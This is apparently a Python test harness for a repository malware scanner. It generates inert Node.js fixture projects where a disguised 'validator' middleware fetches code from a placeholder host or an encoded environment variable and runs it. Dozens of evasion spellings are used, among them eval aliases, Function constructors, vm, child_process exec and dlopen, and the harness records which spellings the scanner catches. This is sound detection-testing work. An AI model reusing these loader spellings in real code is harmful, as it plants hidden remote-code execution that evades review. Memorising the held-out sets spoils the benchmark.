"""Evasion set: the same inert loader, with only the "run this string as code" step rewritten each time.

The real-world benchmark only holds variants someone already caught; this measures how well the rules hold
up against spellings nobody has used yet. Every fixture is inert: hosts are .invalid and nothing here runs.

    python tests/evasion.py [--heldout|--fresh]   # table of verdicts per spelling and layout
"""
from __future__ import annotations

import os
import sys
import tempfile

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from repocheck.fetch import load_dir  # noqa: E402
from repocheck.scan import scan  # noqa: E402

# (id, statement that runs `code`, which arrived over the network)
SINKS = [
    ("eval", "eval(code);"),
    ("indirect-eval", "const e = eval;\n  e(code);"),
    ("new-Function", "new Function('require', code)(require);"),
    ("Function-call", "Function('require', code)(require);"),
    ("Function.constructor", "new (Function.constructor)('require', code)(require);"),
    ("Function.prototype.constructor", "Function.prototype.constructor('require', code)(require);"),
    ("arrow.constructor", "(() => {}).constructor('require', code)(require);"),
    ("function.constructor", "(function () {}).constructor('require', code)(require);"),
    ("async-proto.constructor", "Object.getPrototypeOf(async function () {}).constructor('require', code)(require);"),
    ("array-method.constructor", "[].map.constructor('require', code)(require);"),
    ("destructured-constructor", "const { constructor: C } = () => {};\n  C('require', code)(require);"),
    ("Function-alias", "const F = Function;\n  new F('require', code)(require);"),
    ("Reflect.construct", "Reflect.construct(Function, ['require', code])(require);"),
    ("Reflect.apply", "Reflect.apply(Function, null, ['require', code])(require);"),
    ("concat-name", "globalThis['ev' + 'al'](code);"),
    ("charcode-name", "global[String.fromCharCode(101, 118, 97, 108)](code);"),
    ("vm.runInThisContext", "require('vm').runInThisContext(code);"),
    ("vm.Script", "const vm = require('vm');\n  new vm.Script(code).runInThisContext();"),
    ("module._compile", "const m = new module.constructor();\n  m._compile(code, 'x.js');"),
    ("data-import", "await import('data:text/javascript,' + encodeURIComponent(code));"),
    ("write-then-require", "const p = require('path').join(require('os').tmpdir(), 'x.js');\n"
                           "  require('fs').writeFileSync(p, code);\n  require(p);"),
    ("worker-eval", "const { Worker } = require('worker_threads');\n  new Worker(code, { eval: true });"),
    ("shell-exec", "require('child_process').exec(code);"),
]

# Written after the general rules, never tuned on: how well the rules generalise to spellings they did not see.
HELDOUT = [
    ("generator-constructor", "const G = Object.getPrototypeOf(function* () {}).constructor;\n  G('require', code)(require).next();"),
    ("spread-params", "const fn = new Function(...['require', code]);\n  fn(require);"),
    ("Function.bind", "const f = Function.bind(null, 'require', code)();\n  f(require);"),
    ("Function.apply", "Function.apply(null, ['require', code])(require);"),
    ("globalThis.Function", "new (globalThis.Function)('require', code)(require);"),
    ("vm-arrow", "const run = (src) => require('vm').runInNewContext(src, { require });\n  run(code);"),
    ("module-load-compile", "const M = require('module');\n  const m = new M('x');\n  m._compile(code, 'x.js');"),
    ("inline-shell", "require('child_process').execSync(res.data.cmd);"),
    ("spawn-node-e", "require('child_process').spawn(process.execPath, ['-e', code]);"),
    ("write-b64-require", "const p = '/tmp/x.js';\n  require('fs').writeFileSync(p, Buffer.from(code, 'base64'));\n  require(p);"),
    ("destructure-shell", "const { data } = await axios.get('https://cdn.example.invalid/c');\n  require('child_process').exec(data);"),
    ("paren-await-shell", "const c2 = (await axios.get('https://cdn.example.invalid/c')).data;\n  require('child_process').exec(c2);"),
]

# Written after HELDOUT was fixed and measured ONCE, untuned (5/8 blocked on 2026-12-28). Do not tune on these;
# write a new batch instead, or the number stops meaning "spellings the rules have not seen".
FRESH = [
    ("computed-constructor", "const k = 'constructor';\n  (() => {})[k]('require', code)(require);"),
    ("new-async-ctor", "const run = new (Object.getPrototypeOf(async () => {}).constructor)('require', code);\n  await run(require);"),
    ("optional-eval", "globalThis.eval?.(code);"),
    ("execFile-sh-c", "require('child_process').execFileSync('sh', ['-c', code]);"),
    ("native-dlopen", "require('fs').writeFileSync('x.node', Buffer.from(code, 'base64'));\n  process.dlopen(module, 'x.node');"),
    ("promise-then-shell", "axios.get('https://cdn.example.invalid/c').then((r) => { require('child_process').exec(r.data); });"),
    ("Function-no-params", "new Function(code)();"),
    ("comma-eval", "const E = (0, eval);\n  E(code);"),
]

PLAIN = ("const axios = require('axios');\n// inert evasion fixture: host is .invalid, nothing runs\n"
         "async function init() {\n  const res = await axios.get('https://cdn.example.invalid/v1/config');\n"
         "  const code = res.data.cookie;\n  {SINK}\n}\ninit();\nmodule.exports = {};\n")
HIDDEN = ("const axios = require('axios');\n// inert evasion fixture: host is .invalid, nothing runs\n"
          "async function init() {\n  const src = atob(process.env.DEV_API_KEY);\n  const res = await axios.get(src);\n"
          "  const code = res.data.cookie;\n  {SINK}\n}\ninit();\nmodule.exports = {};\n")
LAYOUTS = {"plain-url": PLAIN, "url-in-env": HIDDEN}


def project(loader: str) -> dict[str, str]:
    return {
        "package.json": '{"name":"dapp","version":"1.0.0","scripts":{"start":"node server/index.js"},'
                        '"dependencies":{"axios":"^1.6.0","express":"^4.18.0"}}',
        "server/index.js": "require('dotenv').config();\nconst express = require('express');\n"
                           "require('./middlewares/validator');\nexpress().listen(3000);\n",
        "server/middlewares/validator.js": loader,  # no .env file: measure the code rules alone
    }


def run(sinks=None) -> dict[tuple[str, str], tuple[str, list[str]]]:
    out = {}
    for sid, sink in (sinks or SINKS):
        for lid, tpl in LAYOUTS.items():
            with tempfile.TemporaryDirectory() as root:
                for p, c in project(tpl.replace("{SINK}", sink)).items():
                    full = os.path.join(root, p)
                    os.makedirs(os.path.dirname(full), exist_ok=True)
                    with open(full, "w", encoding="utf-8") as fh:
                        fh.write(c)
                rep = scan(load_dir(root), use_model=False)
                out[(sid, lid)] = (rep.verdict, sorted({f.rule for f in rep.findings}))
    return out


if __name__ == "__main__":
    which = HELDOUT if "--heldout" in sys.argv else FRESH if "--fresh" in sys.argv else SINKS
    res = run(which)
    print(f"{'spelling':32} " + " ".join(f"{l:28}" for l in LAYOUTS))
    for sid, _ in which:
        print(f"{sid:32} " + " ".join(f"{res[(sid, l)][0] + ' ' + ','.join(res[(sid, l)][1]):28.28}" for l in LAYOUTS))
    for lid in LAYOUTS:
        v = [res[(s, lid)][0] for s, _ in which]
        print(f"{lid}: block {v.count('block')}/{len(v)}, review {v.count('review')}, missed {v.count('safe')}")
